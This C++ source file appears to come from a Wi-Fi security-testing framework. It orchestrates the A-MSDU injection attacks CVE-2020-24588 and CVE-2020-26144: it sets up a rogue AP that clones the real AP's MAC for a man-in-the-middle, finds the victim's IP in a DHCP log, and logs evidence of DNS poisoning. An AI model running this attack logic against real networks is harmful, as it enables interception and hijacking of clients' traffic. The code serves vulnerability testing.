#include "attacks/mc_mitm/amsdu/amsdu_attack.h"
#include <algorithm>
#include <cctype>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <nlohmann/json.hpp>
#include <sstream>
#include <thread>
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/amsdu/amsdu.h"
#include "attacks/mc_mitm/amsdu/amsdu_24588.h"
#include "attacks/mc_mitm/amsdu/amsdu_26144.h"
#include "attacks/mc_mitm/mc_mitm_attack.h"
#include "config/Observer_config.h"
#include "config/RunStatus.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "observer/dmesg_wrapper.h"
#include "system/hw_capabilities.h"
#include "visual/result_helper.h"
using namespace std;

namespace wpa3_tester::amsdu {
constexpr int DHCP_IP_WAIT_MS = 5000;
constexpr int DHCP_IP_POLL_MS = 100;

string normalized_mac(string mac) {
	ranges::transform(mac, mac.begin(), [](const unsigned char c) { return static_cast<char>(tolower(c)); });
	return mac;
}

string find_client_ip_in_dhcp_log(const path &log_path, const string &client_mac) {
	ifstream log_file(log_path);
	if(!log_file) { return {}; }
	const string wanted = normalized_mac(client_mac);
	string found_ip;
	string line;
	while(getline(log_file, line)) {
		const auto tag = line.find("DHCPACK(");
		if(tag == string::npos) { continue; }
		const auto tag_end = line.find(')', tag);
		if(tag_end == string::npos) { continue; }
		istringstream rest(line.substr(tag_end + 1));
		string ip;
		string mac;
		rest >> ip >> mac;
		if(normalized_mac(mac) == wanted) { found_ip = ip; }
	}
	return found_ip;
}

string discover_external_client_ip(RunStatus &rs, const string &client_mac) {
	const auto log_path = rs.run_folder() / "logger" / "dnsmasq_ap.log";
	const auto deadline = chrono::steady_clock::now() + chrono::milliseconds(DHCP_IP_WAIT_MS);
	while(true) {
		auto ip = find_client_ip_in_dhcp_log(log_path, client_mac);
		if(!ip.empty()) { return ip; }
		if(chrono::steady_clock::now() >= deadline) { return {}; }
		this_thread::sleep_for(chrono::milliseconds(DHCP_IP_POLL_MS));
	}
}

void setup_attack(RunStatus &rs) {
	rs.get_actor("rogue_ap")->set_mac_address(rs.get_actor("ap").get(SK::permanent_mac));
	components::client_ap_setup_t(rs);
}

string parse_variant(const nlohmann::json &cfg) {
	const auto it = cfg.find("variant");
	if(it == cfg.end()) { throw config_err("A-MSDU: missing attack_config.variant ('24588' or '26144')"); }
	if(it->is_string()) { return it->get<string>(); }
	if(it->is_number_integer()) { return to_string(it->get<long long>()); }
	throw config_err("A-MSDU: attack_config.variant must be a string or integer ('24588' or '26144')");
}

template<typename Attack>
void run_variant_attack(RunStatus &rs, const nlohmann::json &cfg, Attack &attack) {
	const auto ap = rs.get_actor("ap");
	attack.attacker_dns_v6 = cfg.value("attacker_dns_v6", string("::1"));
	attack.hook_delay_ms = cfg.value("hook_delay_ms", 0);
	if(auto iperf = rs.observer("sta_ap_iperf3")) { (*iperf)->start(rs); }
	// capture DNS queries arriving at attacker_dns_v6 - evidence of successful RDNSS poisoning
	// runs in AP's netns so it sees client->172.16.100.1 traffic (attacker_dns_v6 = ::ffff:172.16.100.1)
	{
		vector<string> cmd = { "tshark", "-i", "any", "-f", "udp port 53", "-l" };
		if(ap[SK::netns]) { cmd.insert(cmd.begin(), { "ip", "netns", "exec", ap.get(SK::netns) }); }
		rs.process_manager.run("attacker_dns_cap", cmd, rs.run_folder());
	}
	rs.process_manager.write_log_all(ATTACK_START_tag);
	attack.run(rs, cfg.at("attack_time").get<int>());
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
}

void run_attack(RunStatus &rs) {
	const auto rogue_client = rs.get_actor("rogue_client");
	const auto rogue_ap = rs.get_actor("rogue_ap");
	const auto client = rs.get_actor("client");
	const auto ap = rs.get_actor("ap");
	rogue_client->set_iface_up();
	rogue_ap->set_iface_up();
	const auto &cfg = rs.config().at("attack_config");
	const string variant = parse_variant(cfg);
	if(variant == "24588") {
		AmsduAttack24588 attack(rogue_client, rogue_ap, client, ap, rs.run_folder());
		attack.trigger_count = cfg.value("trigger_count", 3);
		try {
			attack.victim_ip = client.get(SK::ip_addr);
		} catch(const exception &e) {
			log(LogLevel::INFO,
				"A-MSDU CVE-2020-24588: client IPv4 not available from actor config ({}), trying DHCP discovery",
				e.what());
		}
		if(attack.trigger_count > 0 && attack.victim_ip.empty()) {
			const string client_mac = client.get(SK::mac);
			attack.victim_ip = discover_external_client_ip(rs, client_mac);
			if(!attack.victim_ip.empty()) {
				log(LogLevel::INFO,
					"A-MSDU CVE-2020-24588: external client {} IPv4 from DHCP: {}",
					client_mac,
					attack.victim_ip);
			}
		}
		if(attack.trigger_count > 0 && attack.victim_ip.empty()) {
			log(LogLevel::WARNING, "A-MSDU CVE-2020-24588 disabled: client IPv4 not configured/not found in DHCP log");
		}
		run_variant_attack(rs, cfg, attack);
		return;
	}
	if(variant == "26144") {
		AmsduAttack26144 attack(rogue_client, rogue_ap, client, ap, rs.run_folder());
		log(LogLevel::INFO, "A-MSDU CVE-2020-26144 mode: will inject plaintext EAPOL A-MSDU after MitM");
		run_variant_attack(rs, cfg, attack);
		return;
	}
	throw config_err("A-MSDU: attack_config.variant must be '24588' or '26144'");
}

void stats_attack(const RunStatus &rs) {
	mc_mitm::stats(rs);
	const string mac_str = rs.get_actor("client").get(SK::mac);
	const auto window = visual::helper::get_run_window(rs);
	const auto state_log = rs.run_folder() / "observer" / "client_state" / (mac_str + "_state.log");
	const auto tester_log = rs.run_folder() / "logger" / "tester.log";
	const bool got_mitm = !observer::dmesg::grep_log(state_log, "GotMitm", window).empty();
	const bool injected_26144 = !observer::dmesg::grep_log(tester_log, "CVE-2020-26144: injecting", window).empty();
	const bool flipped_24588 = !observer::dmesg::grep_log(tester_log, "CVE-2020-24588: trigger frame", window).empty();
	// Did the client actually receive the injected ICMPv6 RA? The monitor pcap
	// only proves the bit was flipped; the managed-interface capture proves the
	// client's network stack accepted the injected subframe.
	const auto client_pcap = rs.run_folder() / "observer" / "tshark" / "client_capture.pcap";
	bool client_got_ra = false;
	if(exists(client_pcap)) {
		const auto out = hw_capabilities::run_cmd_output({ "tshark",
															 "-r",
															 client_pcap.string(),
															 "-Y",
															 "icmpv6.type==134",
															 "-c",
															 "1",
															 "-T",
															 "fields",
															 "-e",
															 "frame.number" },
			std::nullopt);
		client_got_ra = out.find_first_not_of(" \t\r\n") != string::npos;
	}
	// DNS query arriving at attacker machine -> synthetic probe sent from client netns
	const auto dns_log = rs.run_folder() / "logger" / "attacker_dns_cap.log";
	const bool dns_queried = !observer::dmesg::grep_log(dns_log, " DNS ").empty();
	nlohmann::json result{};
	result["got_mitm"] = got_mitm;
	result["injected_26144"] = injected_26144;
	result["flipped_24588"] = flipped_24588;
	result["client_got_ra"] = client_got_ra;
	result["dns_queried"] = dns_queried;
	rs.save_result(result);
}
}
